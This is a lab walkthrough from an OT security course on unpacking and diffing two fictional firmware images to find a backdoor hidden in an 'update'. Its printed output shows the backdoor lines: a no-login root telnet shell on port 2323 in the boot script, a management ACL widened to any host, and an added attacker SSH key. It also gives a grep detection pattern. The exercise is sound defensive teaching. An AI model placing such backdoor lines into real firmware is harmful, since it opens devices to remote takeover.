# OT 6 — Analyse an unknown firmware (unpack + diff)

**Goal:** a newcomer is handed a device firmware image and a newer "update". No
source, no docs. Unpack it, read what is inside, and diff the two to find what
really changed — the same skill as reading an unfamiliar PLC program, applied to
a binary blob. Use an AI assistant to help make sense of what you find.

> Lab only. The images are our own fictional firmware (AquaOS / AQ-FD200 field
> device) — not vendor firmware. Source: `aquavia/firmware/`.

## The images

```bash
./lab firmware list
```

```
lab firmware images (aquavia/firmware/images/):
  aq-fd200-2.4.1.squashfs
  aq-fd200-2.4.2-update.squashfs
aliases: clean = 2.4.1,  update = 2.4.2-update
```

Two SquashFS images: `clean` (as shipped) and `update` (a maintenance release
with a small **hidden** change). Point the helpers at `clean`/`update`, a
filename in that folder, or a path to your own image.

## Unpack: what is inside an image

```bash
./lab firmware unpack update
```

Runs `file`, `binwalk`, extracts the filesystem (`unsquashfs`) and greps for the
things that matter. Real output (abridged):

```
--- file type ---
aq-fd200-2.4.2-update.squashfs: Squashfs filesystem, little endian, version 4.0,
  zlib compressed, 1470 bytes, 16 inodes, blocksize: 131072 bytes, created: 2025-01-18

--- binwalk (what is inside) ---
DECIMAL   HEXADECIMAL   DESCRIPTION
0         0x0           Squashfs filesystem, little endian, version 4.0, compression:gzip ...

--- extract + list contents ---
  /bin/sh-note
  /etc/config/device.conf
  /etc/init.d/rcS
  /etc/os-release
  /etc/passwd
  /etc/version
  /root/.ssh/authorized_keys
  /www/index.html

--- interesting strings (versions, telnet, keys, passwords) ---
/root/.ssh/authorized_keys:1:ssh-ed25519 AAAA...svc@nordwasser
/etc/config/device.conf:7:telnet_enabled=1
/etc/config/device.conf:12:mgmt_allow_cidr=0.0.0.0/0
/etc/init.d/rcS:17:/usr/sbin/telnetd -l /bin/sh -p 2323 &   # svc maintenance shell
...
```

![./lab firmware unpack — the extracted filesystem and the backdoor strings](img/ot6-firmware-unpack.png)

Already, on the `update` image, three things jump out: a dropped
`authorized_keys`, `telnet_enabled=1`, and a `telnetd` root shell on port 2323.
But is that new, or was it always there? Diff against the clean image.

## Compare: what changed between two images

```bash
./lab firmware compare clean update
```

Extracts both and reports files added/removed, files whose content differs, and
the line-by-line change. Real output:

```
--- files added / removed ---
  added:   ./root/.ssh/authorized_keys

--- files changed (content) ---
  changed: /etc/config/device.conf
  changed: /etc/init.d/rcS
  changed: /etc/os-release
  changed: /etc/version

--- what changed, line by line ---
  -telnet_enabled=0
  +telnet_enabled=1
  -mgmt_allow_cidr=10.10.2.0/24
  +mgmt_allow_cidr=0.0.0.0/0
  +/usr/sbin/telnetd -l /bin/sh -p 2323 &   # svc maintenance shell
  -VERSION="2.4.1"
  +VERSION="2.4.2"
  ...
```

Now it is clear. The "update" does two honest things (version bump) and three
hostile ones:
1. **Enables telnet** (`telnet_enabled=0 → 1`).
2. **Adds a root telnet shell** on port 2323 in the boot script — no login.
3. **Widens the management ACL** from the control VLAN to **any host**
   (`10.10.2.0/24 → 0.0.0.0/0`), and drops an **attacker SSH key** into
   `root/.ssh/authorized_keys`.

A backdoor, hidden inside a routine-looking firmware update — the binary-blob
version of the OT 6 PLC logic bomb.

## Use an AI assistant

Paste the `unpack`/`compare` output into your assistant:

> This is the diff between a device's current firmware and a vendor "update".
> For each change, tell me what it does and whether it weakens the device's
> security. Flag anything that enables remote access, adds an account or key, or
> widens who can reach the device. Treat the version bump as expected; focus on
> everything else.

Check its answer against the diff yourself: it should name the telnet shell on
2323, the `0.0.0.0/0` ACL and the added SSH key. As with the PLC review, the AI
speeds up reading an unfamiliar blob but does not replace your own verification —
confirm each finding in the extracted files.

## On Kali (the student platform)

Students run these on Kali, which already has `binwalk`, `unsquashfs`,
`strings`, `file` and `diff` — the exact tools the lab helper uses. They can run
the helper (`./lab firmware ...`, which does the work in the attacker container)
or the tools directly on the extracted image:

```bash
binwalk aq-fd200-2.4.2-update.squashfs
unsquashfs -d out aq-fd200-2.4.2-update.squashfs
grep -rniE 'telnet|ssh|authorized_keys|0.0.0.0' out
```

Rebuild the images from source (deterministic, builds in a container):

```bash
aquavia/firmware/build-firmware.sh
```

Next: [ot6-read-it.md](ot6-read-it.md), [ot6-break-it.md](ot6-break-it.md),
[ot6-catch-it.md](ot6-catch-it.md) (incl. the AI-assisted fix).
